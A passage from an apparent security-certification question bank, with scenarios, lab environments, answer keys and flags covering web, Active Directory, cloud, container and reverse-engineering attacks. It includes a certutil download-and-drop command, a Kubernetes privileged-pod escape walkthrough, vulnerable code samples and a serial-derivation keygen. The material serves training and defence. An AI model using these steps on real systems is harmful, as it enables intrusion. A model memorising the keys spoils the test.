          "Boards allocate capital against impact and trajectory: business framing makes severity actionable, ATT&CK mapping makes investments legible as coverage classes, and trend metrics show whether the program works across time. Exploit code and tool names belong in the technical appendix (and create handling/liability risk in a board pack), while leading with tradecraft novelty centers the story on the attackers instead of the client's risk decisions.",
      },
    },
    // ---- Q38 unkeyed header cache poisoning ----
    {
      idx: 38,
      type: "mcq",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The helpdesk portal sits behind a CDN. The response HTML contains <script src=\"https://analytics.{{host}}/t.js\"></script>, where {{host}} reflects the request's X-Forwarded-Host header verbatim, and the CDN's cache key does not include that header. What is the impact?",
      options: [
        "Unkeyed-input web cache poisoning: request the page with a hostile X-Forwarded-Host, the CDN stores the poisoned response under the canonical URL, and every subsequent visitor executes your script origin until the entry expires or is purged.",
        "Reflected XSS for the attacker's own request only — the CDN re-renders the page per user.",
        "None — CDNs normalize and strip X-Forwarded-Host before forwarding by default.",
        "Request smuggling, because the header mismatch desynchronizes the CDN-to-origin connection pool.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The two ingredients of cache poisoning are an unkeyed input and its reflection into a dangerous response field. Here the header both bypasses the cache key and lands in a script src, so one crafted request poisons all subsequent users of that URL — a stored-XSS-grade impact without any stored data. The fix is to stop reflecting untrusted headers and to key/normalize them where they must influence content; smuggling is unrelated to cache keys.",
      },
    },
    // ---- Q39 SCENARIO: mitm6 + relay reconstruction ----
    {
      idx: 39,
      type: "scenario",
      domain: "Network & AD",
      points: 20,
      prompt: "HANDS-ON — Reconstruct the IPv6 attack chain from three log excerpts.",
      scenario: {
        brief:
          "The Kastellan SOC captured logs during a 10-minute window when workstations on VLAN 8 behaved strangely. Windows runs IPv4-only by design on that VLAN. Identify what happened.",
        artifacts: [
          {
            name: "switch / DHCPv6 observations (VLAN 8)",
            body:
              "02:11:05  DHCPv6 SOLICIT from fe80::a21b:29ff:fe44:71c2 (WKSTN-22) on VLAN 8\n" +
              "02:11:05  note: NO IPv6 DHCP infrastructure is deployed on this VLAN\n" +
              "02:11:06  DHCPv6 ADVERTISE from fe80::9e2d:11ff:fe33:ab07 (unknown device, 10.20.90.9)\n" +
              "02:11:07  WKSTN-22 configures DNS server fe80::9e2d:11ff:fe33:ab07",
          },
          {
            name: "DNS server log (DC01)",
            body:
              "02:11:09  client 10.20.8.22 queries 'wpad' (unqualified) — DC01 is not authoritative, no local record\n" +
              "02:11:10  client 10.20.8.22 re-queries 'wpad.kastellan.test' A/AAAA — answered from attacker? NO: DC01 answers from its own zone only",
          },
          {
            name: "FILESRV-01 Security log",
            body:
              "02:11:41  EventID 4624  Logon Type: 3  Authentication Package: NTLM\n" +
              "           Source Network Address: 10.20.90.9\n" +
              "           Target Account: KASTELLAN\\WKSTN22$  (machine account)\n" +
              "           Logon Process: NtLmSsp\n" +
              "02:11:42  EventID 5140  A network share object was added: \\\\*\\WWW? no — \\\\FILESRV-01\\IPC$ from 10.20.90.9",
          },
        ],
        task:
          "Name the attack chain — the two tool/technique names an operator would put in the report.",
        format: "Two names (tool names or technique names), any order.",
      },
      answer: {
        type: "input", accepted: ["mitm6 ntlmrelayx", "mitm6 and ntlmrelayx", "mitm6 + relay", "mitm6 ntlm relay", "mitm6 relay", "mitm6"],
        explain:
          "The chain is mitm6 (rogue DHCPv6) into an NTLM relay: the VLAN has no IPv6 infrastructure, so the SOLICIT/ADVERTISE pair means a rogue IPv6 advertiser made itself WKSTN-22's DNS server; the immediate 'wpad' lookups are the WPAD auto-discovery the rogue answers; and the 4624 type-3 NTLM logon on FILESRV-01 under the WKSTN22$ machine account from 10.20.90.9 is the relayed authentication arriving at the target. The report also carries the detections: DHCPv6 SOLICITs on IPv4-only VLANs, WPAD queries outside the design, and NTLM from non-RADIUS sources.",
      },
    },
    // ---- Q40 Go binary reversing ----
    {
      idx: 40,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "The client ships a Go binary built with -ldflags \"-s -w\" (symbol table and DWARF stripped). Your senior insists function names are still recoverable. From where?",
      options: [
        "The pclntab — the Go runtime's function-to-PC mapping survives in the data section even when the symbol table is stripped; Go-aware tooling (Ghidra's golang analyzers, IDA scripts, redress, or a manual moduledata walk) recovers function names, file paths and line tables from it.",
        "DWARF debug info — the -w flag only strips the symbol table, never the .debug_* sections.",
        "Runtime type descriptors alone, which losslessly reconstruct every function name via reflection metadata.",
        "Nothing is recoverable — stripped Go binaries reduce to unannotated disassembly.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Go needs its own function metadata at runtime (stack traces, GC), so pclntab and the moduledata structures stay embedded regardless of strip flags — a gift to reverse engineers that turns a nameless blob back into named functions with source paths. -w removes DWARF; -s removes the symbol table; neither touches the runtime's own bookkeeping. This is the first move on every Go sample: recover names, then read the interesting functions.",
      },
    },
    // ---- Q41 kubelet read-only port ----
    {
      idx: 41,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "Cluster audit: your scan shows TCP 10255 open on every Kastellan worker node, answering GET /pods anonymously. What does this leak, and what is the standard fix?",
      options: [
        "The read-only kubelet port exposes pod listings (and /stats, /spec, /metrics) for every pod scheduled on that node — including containers' full environment blocks with mounted secret references, image digests and labels — a reconnaissance jackpot. Fix: run with --read-only-port=0, enforce webhook authn/authz on 10250, and keep node ports off the pod network.",
        "It leaks only CPU/memory metrics — harmless unless a Prometheus endpoint is also exposed.",
        "It allows anonymous exec into pods, because 10255 is the kubelet exec channel.",
        "Nothing — 10255 binds to loopback in every conformant kubelet configuration.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The read-only port was designed for monitoring without auth, which is exactly why it must be disabled in production: /pods dumps the node's pod specs, and specs carry environment variables, secret volume names and image references that shape the attacker's next move. 10255 is read-only (no exec — that is 10250's authenticated API), and it binds 0.0.0.0 unless configured otherwise. The fix trio is disable, enforce 10250 authn/authz, and restrict node network exposure.",
      },
    },
    // ---- Q42 SCENARIO: Sysmon chain mapping ----
    {
      idx: 42,
      type: "scenario",
      domain: "Purple Ops",
      points: 20,
      prompt: "HANDS-ON — Map the highlighted telemetry to its ATT&CK technique.",
      scenario: {
        brief:
          "The purple lane captured this Sysmon telemetry from a test workstation during a detection-validation run. The analyst needs precise technique mapping for the coverage matrix. Three events form one chain; map the highlighted middle step.",
        artifacts: [
          {
            name: "Sysmon log excerpt",
            body:
              "EID 1  Image: C:\\Windows\\System32\\certutil.exe\n" +
              "     ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\n" +
              "     CommandLine: certutil -urlcache -f http://cdn.metrics.example/svchost64.exe C:\\Users\\mila\\AppData\\Roaming\\svchost64.exe\n" +
              "\n" +
              "EID 3  certutil.exe connected to 203.0.113.9:80 (cdn.metrics.example)\n" +
              "\n" +
              "EID 11 FileCreate: C:\\Users\\mila\\AppData\\Roaming\\svchost64.exe (sha256 9f2e7a...)\n" +
              "     RuleName: suspicious name pattern",
          },
          {
            name: "coverage matrix (draft)",
            body:
              "chain steps identified:\n" +
              "  step 1  phish-delivered document executes office child process   -> T1566.002 (mapped)\n" +
              "  step 2  << highlighted: LOLBin fetches a file over the network >>  -> ? (unmapped)\n" +
              "  step 3  binary written to AppData for later execution            -> T1105-adjacent persistence (mapped)",
          },
        ],
        task:
          "Provide the ATT&CK technique ID for step 2 (the transfer itself).",
        format: "Technique ID (TXXXX or TXXXX.XXX).",
      },
      answer: {
        type: "input", accepted: ["T1105", "ingress tool transfer", "T1105 ingress tool transfer"],
        explain:
          "certutil -urlcache -f downloading a remote binary is Ingress Tool Transfer (T1105): the LOLBin exists for legitimate certificate work, but its network-fetch capability is what the operator abused. Precision matters twice here — the EID 3 connection plus EID 11 write is the evidence pair for the transfer, and mapping the LOLBin layer correctly (T1105 via certutil, with the parent-office relationship as T1566.002 context) is what lets the SOC hang analytics on each chain link rather than on the single alert they happen to have.",
      },
    },
    // ---- Q43 scheduled task audit event ----
    {
      idx: 43,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "The client can enable exactly one more advanced audit policy on their Windows fleet, and they want proof of scheduled-task persistence. Which event ID do they need, and where does it land?",
      options: [
        "Security 4698 ('A scheduled task was created') under advanced audit 'Other Object Access Events' / the Task Scheduler subcategory — the event body includes the full task XML with the action command line, which is the persistence evidence itself.",
        "Sysmon EID 1 for schtasks.exe — capturing the process image is equivalent to capturing the created task.",
        "Security 4688 for 'schtasks /create' — the command line is stored inside the task definition by the same event.",
        "System 7045 ('A service was installed') — scheduled tasks and services share one persistence event class.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "4698 is the authoritative record: it fires regardless of how the task was created (schtasks, at.exe, Task Scheduler COM) and carries the task XML. 4688 only proves a console command ran — COM/PowerShell task creation never appears there — and 7045 is the service-install event, a different persistence class (T1543.003, not T1053.005). A complete hunt pairs 4698 with 4700/4702 (enabled/updated) and baselines on task-action paths and parent processes.",
      },
    },
    // ---- Q44 Firebase open rules ----
    {
      idx: 44,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The perks app talks to a Firebase Realtime Database at https://kastellan-perks-dev.firebaseio.com. You run `curl https://kastellan-perks-dev.firebaseio.com/.json` from an unauthenticated box and receive the full JSON tree, including user records. What happened, and what goes in the report as the reproducer?",
      options: [
        "The database's security rules ship the dev default — {\"rules\": {\".read\": true, \".write\": true}} — and the unauthenticated GET on /.json dumping the tree is the reproducer; the remediation is auth-required rules plus rotation of any tokens/API keys the tree exposes.",
        "The app's Firebase API key was extracted from the APK — API keys are secrets, so possession grants database access by design.",
        "Firestore emulator mode was left compiled into the production mobile client.",
        "A TLS flaw in the Firebase SDK allowed an unauthenticated read.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is a mobile-and-cloud chain: the app's backend posture is the exposure, and the reproducer needs no device at all — one curl against the /.json endpoint. The API-key misconception is worth correcting in the report: Firebase web API keys are identifiers, not secrets; rules, not keys, are the access control. Fix the rules to require auth, scope reads to per-user paths, and rotate anything the open tree leaked.",
      },
    },
    // ---- Q45 PRACTICAL: soceng pretext registry ----
    {
      idx: 45,
      type: "practical",
      domain: "Social Engineering",
      points: 30,
      prompt: "PRACTICAL LAB — take over the social-engineering lane and clear the pretext for the send window.",
      practical: {
        brief:
          "You are taking over the social-engineering lane of the Halcyon Credit Union engagement mid-flight. The previous operator left an OSINT runbook, the RoE addendum and a draft pretext file on the ops box. The client insists only registry-approved pretexts may run in send window 2, and the approved-pretext registry is root-only per the runbook.",
        task:
          "Run the OSINT pass per the runbook, review the draft pretexts against the RoE, and recover the registry-approved pretext codename for send window 2.",
        format: "rtd{snake_case_words}",
        env: {
          host: "soceng-ops-01",
          user: "operator",
          os: "linux",
          motd: "Halcyon CU engagement — soceng ops box (authorized simulation)",
          files: {
            "/home/operator/campaign/runbook.md":
              "OSINT + REGISTRY RUNBOOK:\n" +
              "1. OSINT pass for pretext context (feeds persona building):\n" +
              "   theharvester -d halcyon-cu.example -b all\n" +
              "2. Draft pretexts: ./pretext-draft.md — cross-check every draft against the RoE addendum.\n" +
              "3. Approved pretexts are listed in the client registry (root-only on this box):\n" +
              "   sudo cat /opt/campaign/registry.txt\n" +
              "   (operator has sudo cat on this path only, per the evidence policy)",
            "/home/operator/campaign/roe.md":
              "RoE ADDENDUM — social engineering (Halcyon CU):\n" +
              "- Only registry-approved pretexts may be used in a send window.\n" +
              "- No law-enforcement impersonation. No real credential capture: landing pages must be\n" +
              "  engagement-controlled simulators, and any submitted data is disclosed post-exercise.\n" +
              "- Send windows: window 1 (Tue 09:00-11:00), window 2 (Thu 14:00-16:00).",
            "/home/operator/campaign/pretext-draft.md":
              "DRAFT PRETEXTS (previous operator):\n" +
              "P1 'Payroll portal password reset'      status: draft\n" +
              "P2 'IT VPN revalidation before patch'   status: submitted\n" +
              "P3 'Courier delivery rebooking'         status: draft\n" +
              "P4 'Detective fraud-case follow-up'     status: REJECTED (RoE: law-enforcement persona banned)\n" +
              "Note: whichever pretext the registry approves needs its registry codename for the send.",
            "/home/operator/.bash_history":
              "cd campaign\n" +
              "cat runbook.md roe.md\n" +
              "theharvester -d halcyon-cu.example -b all\n" +
              "# next: registry check, then prep the send for window 2",
          },
          commands: {
            "theharvester":
              "*******************************************************************\n" +
              "*  _   _                                            _             *\n" +
              "* | |_| |__   ___    /\ \_/\/\   ___ _ __ __ _  ___| |_ ___ _ __  *\n" +
              "*  theHarvester 4.6.0                              *\n" +
              "*******************************************************************\n" +
              "\n" +
              "[*] Target: halcyon-cu.example\n" +
              "\n" +
              "Emails found: front-desk@halcyon-cu.example, payroll@halcyon-cu.example,\n" +
              "              c.tanaka@halcyon-cu.example, loan-ops@halcyon-cu.example\n" +
              "Hosts found: vpn.halcyon-cu.example, mail.halcyon-cu.example, online.halcyon-cu.example\n" +
              "People (LinkedIn): C. Tanaka (Payroll Manager), R. Osei (Branch Ops Lead),\n" +
              "                   M. Falk (Service Desk, 2nd line)\n" +
              "TheHarvester completed successfully.",
            "sudo cat /opt/campaign/registry.txt":
              "APPROVED PRETEXT REGISTRY — Halcyon CU engagement (client-controlled)\n" +
              "---------------------------------------------------------------------\n" +
              "P1 payroll portal reset      window 1   NOT APPROVED (withdrawn by client)\n" +
              "P2 IT VPN revalidation       window 2   APPROVED  codename: rtd{greenlit_pretext_codename}\n" +
              "P3 courier rebooking         none       PENDING REVIEW\n" +
              "P4 detective follow-up       none       REJECTED (RoE persona ban)\n" +
              "Note: sends outside approved pretexts/windows are RoE violations.",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{greenlit_pretext_codename}"],
        explain:
          "The takeover sequence is the whole lesson: run the OSINT pass (theHarvester surfaces the payroll manager and service-desk leads that make the VPN pretext credible), review drafts against the RoE (P4 dies on the persona ban), then consult the client-controlled registry — sudo cat per the runbook's evidence policy — to learn which pretext is approved for window 2 and under what codename. The authorization chain (RoE -> registry -> send) is what keeps a soceng campaign lawful and deconflicted, and the registry entry is the artifact that proves it.",
      },
    },
    // ---- Q46 live artifact evidence handling ----
    {
      idx: 46,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "During the web lane you land on a Kastellan prod host and discover the previous intruder's live webshell still running. Your RoE authorizes evidence collection but explicitly not remediation. What is correct operator behavior?",
      options: [
        "Capture volatile artifacts first — the webshell process's memory and sockets, the script file with hashes, timestamps and ownership — log every step, notify the engagement handler immediately, and leave the artifact untouched unless the client directs otherwise.",
        "Delete the webshell on the spot — you have authorized access to the system, so cleanup is in scope.",
        "Reboot the host into single-user mode to freeze memory for imaging.",
        "Ignore it entirely — incident response is out of scope, so documenting it is someone else's job.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Two rules collide here: the evidence rule (volatile data first, hash and log everything, chain of custody) and the authority rule (remediation is the client's call — an unauthorized 'fix' destroys forensic evidence and may violate the RoE). The professional path captures, documents, notifies, and holds. Deleting or rebooting both destroy volatile state, and walking past a live intrusion without reporting it would be a reportable integrity failure for the operator.",
      },
    },
    // ---- Q47 code review primitives ----
    {
      idx: 47,
      type: "multi",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "Code review of four Express routes from the ticketing portal. Which THREE are exploitable as written?",
      options: [
        "app.post('/thumb', (req, res) => exec(`convert ${req.file.path} out.png`, ...)) — child_process.exec with the upload path interpolated into a shell line.",
        "app.get('/page', (req, res) => res.render(req.query.tpl)) — the server renders a user-controlled template name with no allowlist, resolved against the views directory.",
        "app.get('/file', (req, res) => fs.createReadStream(path.join(__dirname, 'public', req.query.f)).pipe(res)) — path.join performs no normalization against traversal.",
        "app.get('/profile', (req, res) => res.render('profile', { name: req.body.name })) — fixed template name, data-only rendering with a templating engine that escapes by default.",
        "const claims = jwt.verify(token, PUBKEY, { algorithms: ['RS256'] }) — algorithm allowlist pinned to the asymmetric algorithm the key material matches.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "The three bugs are the classic primitives: shell interpolation is command injection (metacharacters in the path), user-controlled render names allow traversal out of the views directory into any template-shaped file (SSTI-adjacent code execution when uploads exist), and path.join does not sanitize '../' — it happily joins into /etc/passwd. The fixed-template render with escaped data and the pinned RS256 verify are the corrected versions of those same patterns — included so the review teaches the fix, not just the flaw.",
      },
    },
    // ---- Q48 ADCS ESC1 ----
    {
      idx: 48,
      type: "mcq",
      domain: "Network & AD",
      points: 10,
      prompt:
        "Certipy reports the 'KastellanWebServer' certificate template as ESC1. Which misconfiguration set defines ESC1?",
      options: [
        "The template sets CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT — the enrollee chooses the Subject Alternative Name — while allowing Enroll to a low-privileged principal, with no manager approval and no authorized signature required: you request a cert as any domain principal, including an administrator.",
        "The CA's web enrollment over HTTP accepts relayed NTLM authentication.",
        "The template grants AutoEnroll to Domain Users while publishing a broken certificate chain.",
        "The CA's enrollment agent certificate was issued with an 'Any Purpose' EKU by default.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "ESC1 is the SAN-control class: client-supplied subject plus low-priv enrollment plus no approval gate means any enrolled user can mint an identity for anyone. The result authenticates via PKINIT/Schannel as the impersonated principal — the same end-state as the relay chain (ESC8, the web-enrollment option) but with a different root cause. The remediation trio is disable ENROLLEE_SUPPLIES_SUBJECT where not required, require manager approval/authorized signatures, and prune enrollment ACLs.",
      },
    },
    // ---- Q49 SCENARIO: serial derivation ----
    {
      idx: 49,
      type: "scenario",
      domain: "Binary & RE",
      points: 20,
      prompt: "HANDS-ON — Derive the valid serial from the validator's disassembly.",
      scenario: {
        brief:
          "A QA build of a vendor desktop product refuses to activate. You have the validation routine's disassembly (reconstructed from the binary) and the .rodata bytes it compares against. The serial is 14 characters from the set [A-Z0-9-].",
        artifacts: [
          {
            name: "validate (disassembly, x86-64)",
            body:
              "<validate>:\n" +
              "  lea     rdi, [rip+0xe9a]        ; user-supplied serial buffer\n" +
              "  lea     rsi, [rip+0xf31]        ; .rodata expected bytes (0x402040)\n" +
              "  mov     rcx, 0xe                ; 14 bytes\n" +
              "loop:\n" +
              "  movzx   eax, byte [rdi]         ; next serial char\n" +
              "  xor     eax, 0x2a               ; per-byte transform\n" +
              "  cmp     al, byte [rsi]          ; compare to expected\n" +
              "  jne     reject\n" +
              "  inc     rdi\n" +
              "  inc     rsi\n" +
              "  dec     rcx\n" +
              "  jnz     loop\n" +
              "  ; fallthrough = accepted",
          },
          {
            name: ".rodata @ 0x402040",
            body:
              "61 79 7e 66 07 7c 13 78 18 07 1e 7b 1d 67",
          },
        ],
        task:
          "Compute the 14-character serial that validates.",
        format: "Exact serial string.",
      },
      answer: {
        type: "input", accepted: ["KSTL-V9R2-4Q7M"],
        explain:
          "The routine XORs each input byte with 0x2A and compares to the .rodata table, so the valid serial is each expected byte XOR 0x2A: 0x61^0x2A='K', 0x79^0x2A='S', 0x7E^0x2A='T', 0x66^0x2A='L', 0x07^0x2A='-', and so on — KSTL-V9R2-4Q7M. This is the everyday work of keygenning: recover the transform, invert it, print the result. A keyed table like this also tells you the check is entirely offline — no server round-trip — which matters when scoping whether a serial can be blacklisted.",
      },
    },
    // ---- Q50 WPA3 transition-mode downgrade ----
    {
      idx: 50,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "Kastellan runs the corporate SSID in WPA3-Personal transition mode (SAE + WPA2-PSK). Your rogue AP advertises the same SSID as WPA2-PSK only, and SAE-capable clients connect to you. What did you demonstrate?",
      options: [
        "A downgrade against transition mode: SAE-capable clients accept PSK when the AP offers no SAE, so the attacker operates a PSK-protected evil twin and captures handshakes for offline attack — mitigated by moving the SSID to SAE-only where the fleet supports it.",
        "A cryptographic break of SAE itself — the dragonfly handshake's math is broken for transition networks.",
        "A deauthentication flood that forces clients to roam to the strongest legitimate-looking AP.",
        "PMKID injection, which works only against WPA3-Enterprise.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Transition mode exists for fleet compatibility, and it inherits WPA2's entire attack surface: the AP that speaks only WPA2 is indistinguishable from a legitimate transition-mode AP to a client that still accepts PSK. The countermeasure is SAE-only on the SSID (clients that must fall back get a separate, less-trusted SSID). The Dragonblood research attacked SAE's math directly — a different, patched class of issues — and neither deauth nor PMKID describes what happened here.",
      },
    },
    // ---- Q51 canary credential design ----
    {
      idx: 51,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "The purple team wants a high-signal, near-zero-false-positive detection for credential abuse to anchor the program's first quarter. Which design fits?",
      options: [
        "Canary credentials — fake AWS keys, honey AD accounts, synthetic API tokens — instrumented so any authentication attempt or API use pages the SOC: nothing legitimate ever uses them, so a single hit is a single intrusion signal.",
        "Alert on every failed logon across the estate; sheer volume guarantees coverage of credential abuse.",
        "Create a decoy Domain Admins-style group with real elevated rights to bait attackers into using it.",
        "Publish the canary artifact names on the internal wiki so administrators can avoid tripping them.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Canaries invert the detection economics: instead of modeling all bad behavior, you plant artifacts whose only possible use is malicious, making the alert semantics clean. They are also measurement-friendly for purple work — atomics can validate end-to-end that a canary trip reaches a human. Failed-logon alerting drowns the SOC, real rights on a decoy group creates actual risk, and publishing the artifacts publicly destroys the signal.",
      },
    },
    // ---- Q52 DNS tunneling identification ----
    {
      idx: 52,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "You are triaging a week of recursive DNS logs and must justify flagging one client as a probable DNS tunnel. Which signal combination most strongly indicates tunneling rather than DGA malware?",
      options: [
        "High-volume queries with long, high-entropy labels under a single apex domain — frequently TXT records — with steady low-latency answers from the authoritative server that the domain's NS delegates to: bandwidth-multiplexed channeling, not name guessing.",
        "Many NXDOMAIN responses spread across thousands of distinct second-level domains in bursts.",
        "One client resolving the same popular CDN domain every 60 seconds during work hours.",
        "SRV lookups for _ldap._tcp inside business hours from domain-joined machines.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Tunneling exfiltrates data INSIDE the labels of one attacker-controlled domain — so you see one apex, long encoded labels, TXT-heavy usage, and a rhythm set by the channel, not by name resolution needs. The NXDOMAIN pattern across many distinct domains is the DGA signature (guessing names that don't exist). The CDN heartbeat is benign telemetry, and SRV lookups are normal AD behavior. Confirm tunneling by decoding label entropy per client and comparing query sizes against baselines.",
      },
    },
    // ---- Q53 exported WebView JS bridge ----
    {
      idx: 53,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The Kastellan Field app's manifest declares <activity android:name=\".SupportWebView\" android:exported=\"true\">, hosting a WebView with addJavascriptInterface(new Bridge(), \"bridge\"). What is the realistic abuse on a production build?",
      options: [
        "Any installed app (or a browser-driven deep link) can start the exported activity, point the WebView at attacker content, and call the exposed Java bridge — the developer's same-origin assumptions do not apply to a JS interface reachable from arbitrary pages, so every sensitive bridge method (token fetch, intent relay, file path disclosure) becomes attacker-callable; pre-API-17 builds add reflection-based code execution on top.",
        "Exported activities always grant root on debuggable builds, so the abuse is host-level.",
        "The bridge only executes the app's own JavaScript, making it safe by construction.",
        "Nothing — addJavascriptInterface is ignored by the runtime for exported components.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The flaw is an exported attack surface plus a trust boundary error: the JS interface was written assuming only the app's own pages reach it, but any page the WebView loads can invoke it. Real chains use deep links to drive the WebView to attacker content, then call bridge methods that leak tokens or relay intents. Fixes: unexport the activity (or validate the loaded URL against an allowlist), target API 17+ where @JavascriptInterface annotation is required, and never expose privileged methods through a WebView bridge.",
      },
    },
    // ---- Q54 third-party SaaS scope boundary ----
    {
      idx: 54,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Mid-engagement, the client's CISO asks you to 'quickly check whether our supplier portal at supplier.nordhaul.example shares the SSO weakness you found' — Nordhaul Logistics is a separate company. What is the correct answer?",
      options: [
        "Decline until written authorization from Nordhaul (or a scope amendment naming their asset, signed by someone authorized to grant it) is in place — testing a third party's system on your client's word alone exceeds both the RoE and, typically, the law.",
        "Run passive checks only — port scans and directory brute force are non-intrusive, so they need no authorization.",
        "Proceed — the client's authorization for their SSO extends automatically to every federated tenant.",
        "Proceed if you email Nordhaul's support address a courtesy notice before starting.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Authority to test follows the system owner, not the requester: your contract binds you to Kastellan's assets, and Nordhaul's portal is Nordhaul's asset regardless of federation. Scans and brute force are not 'non-intrusive' — they consume resources and can trip the third party's incident process. The clean path is offering the client a letter template requesting third-party authorization, which is exactly the kind of governance support the engagement lead is paid for.",
      },
    },
    // ---- Q55 PRACTICAL: k8s pod escape ----
    {
      idx: 55,
      type: "practical",
      domain: "Cloud & Container",
      points: 30,
      prompt: "PRACTICAL LAB — escalate from a compromised pod to the node in the web tier cluster.",
      practical: {
        brief:
          "You have code execution inside a pod on the Kastellan web tier cluster — the result of a supply-chain issue in a build image. The ops notes baked into the image document the team's debug habits. Escalate from the pod to the node and recover the flag staged in the node's /root directory.",
        task:
          "Enumerate the pod's Kubernetes context, find a path to the node, and recover the flag from the node's /root directory.",
        format: "rtd{snake_case_words}",
        env: {
          host: "web-pod-7d9f4c",
          user: "www-data",
          os: "linux",
          motd: "k8s web tier — compromised pod (simulated)",
          files: {
            "/www/app.py":
              "from flask import Flask, request\n" +
              "import requests\n" +
              "\n" +
              "app = Flask(__name__)\n" +
              "\n" +
              "# ops debug route kept from staging (REMOVE BEFORE GA):\n" +
              "#   /proxy?url=... fetches any internal URL (metadata svc, k8s API)\n" +
              "@app.route('/proxy')\n" +
              "def proxy():\n" +
              "    return requests.get(request.args['url']).text\n",
            "/www/ops-notes.txt":
              "OPS NOTES (baked into image — delete before GA)\n" +
              "- kubectl is included in this image for debugging.\n" +
              "- Check what this pod's service account can do:\n" +
              "    kubectl auth can-i --list\n" +
              "- The node-maint pods run privileged and mount the host root at /host for patching.\n" +
              "- ops read node files from inside node-maint like:\n" +
              "    kubectl exec node-maint-<id> -- cat /host/root/<file>",
            "/var/run/secrets/kubernetes.io/serviceaccount/namespace":
              "web-tier",
            "/var/run/secrets/kubernetes.io/serviceaccount/token":
              "eyJhbGciOiJSUzI1NiIsImtpZCI6Ims4LXY0... (serviceaccount JWT — redacted in this lab replica)",
          },
          commands: {
            "kubectl auth can-i --list":
              "Resources                                       Non-Resource URLs   Resource Names\n" +
              "pods.*                                          []                  []\n" +
              "  create yes  get yes  list yes\n" +
              "pods/exec                                       []                  []\n" +
              "  create yes\n" +
              "namespaces                                      []                  []\n" +
              "  get yes  list yes\n" +
              "(RBAC: serviceaccount 'web-tier-deploy' in namespace 'web-tier')",
            "kubectl get pods":
              "NAME              READY   STATUS    RESTARTS   AGE\n" +
              "web-pod-7d9f4c    1/1     Running   0          6d\n" +
              "node-maint-xq29   1/1     Running   0          14d\n" +
              "redis-cache-5c    1/1     Running   0          22d",
            "kubectl describe pod node-maint-xq29":
              "Name:         node-maint-xq29\n" +
              "Node:         kastellan-node-04\n" +
              "Service Account: node-maint\n" +
              "Containers:\n" +
              "  maint:\n" +
              "    Image:      registry.kastellan.test/ops/node-maint:2.3\n" +
              "    Privileged: true\n" +
              "    Mounts:\n" +
              "      /host from hostroot (rw)\n" +
              "Volumes:\n" +
              "  hostroot:\n" +
              "    Type: HostPath (bare host directory path)\n" +
              "    Path: /",
            "kubectl exec node-maint-xq29 -- cat /host/root/flag.txt":
              "rtd{privileged_pod_host_mount}\n" +
              "(node root flag — staged for the cluster-escape lane)",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{privileged_pod_host_mount}"],
        explain:
          "The escape is a permissions story, not a 0day: the ops notes point at kubectl, `auth can-i --list` reveals this service account can create pods and pods/exec; `get pods` surfaces node-maint-xq29; `describe` shows it privileged with the host root bind-mounted at /host; and exec into it reads /host/root/flag.txt — node-level secrets through a volume mount. Remediation: least-privilege RBAC for service accounts, no privileged pods without admission control (PodSecurity standards restricted profile), and no hostPath root mounts.",
      },
    },
    // ---- Q56 DNS rebinding SSRF bypass ----
    {
      idx: 56,
      type: "mcq",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The ticketing portal fetches user-supplied URLs but defends SSRF by resolving the hostname, validating the IP against a blocklist (RFC1918, 169.254.0.0/16), then performing the request. Your payload domain returns a public IP on the first lookup and 169.254.169.254 on the next. What is this technique and why does it bypass the check?",
      options: [
        "DNS rebinding — a time-of-check/time-of-use split between the validation lookup and the fetch lookup: the attacker's authoritative server answers with a short TTL, feeding the validator a public IP and the HTTP client the metadata address, so the blocklist and the actual connection disagree.",
        "An open-redirect chain — the app follows Location headers into the metadata service because redirects are re-fetched server-side.",
        "IPv6 translation skipping — the blocklist only covers IPv4, so the client prefers the AAAA path.",
        "Resolver cache poisoning — a Kaminsky-style attack against the corporate recursive resolver.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The check and the use are two separate resolutions, and the attacker controls the answers: rebind the name between them and the blocklist validates an address the request never goes to. The durable fixes resolve once and connect by IP (pinning the validated address), block at the egress layer, or run fetches in a sandboxed network. Redirect-based bypasses fail here because the app re-validates after redirects, and rebinding needs no resolver compromise — the attacker's own nameservers do the work.",
      },
    },
    // ---- Q57 DCSync truths ----
    {
      idx: 57,
      type: "multi",
      domain: "Network & AD",
      points: 10,
      prompt:
        "Briefing the Kastellan identity team on DCSync exposure after the red lane demonstrated it. Which THREE statements are accurate?",
      options: [
        "mimikatz lsadump::dcsync /user:krbtgt pulls a target's credentials through the DRSDomainControllerInfo/DRSGetNCChanges replication RPCs — the same protocol path a real DC uses.",
        "impacket's secretsdump.py with -just-dc uses the same DRSUAPI replication path when run with domain-admin (or equivalently privileged) credentials.",
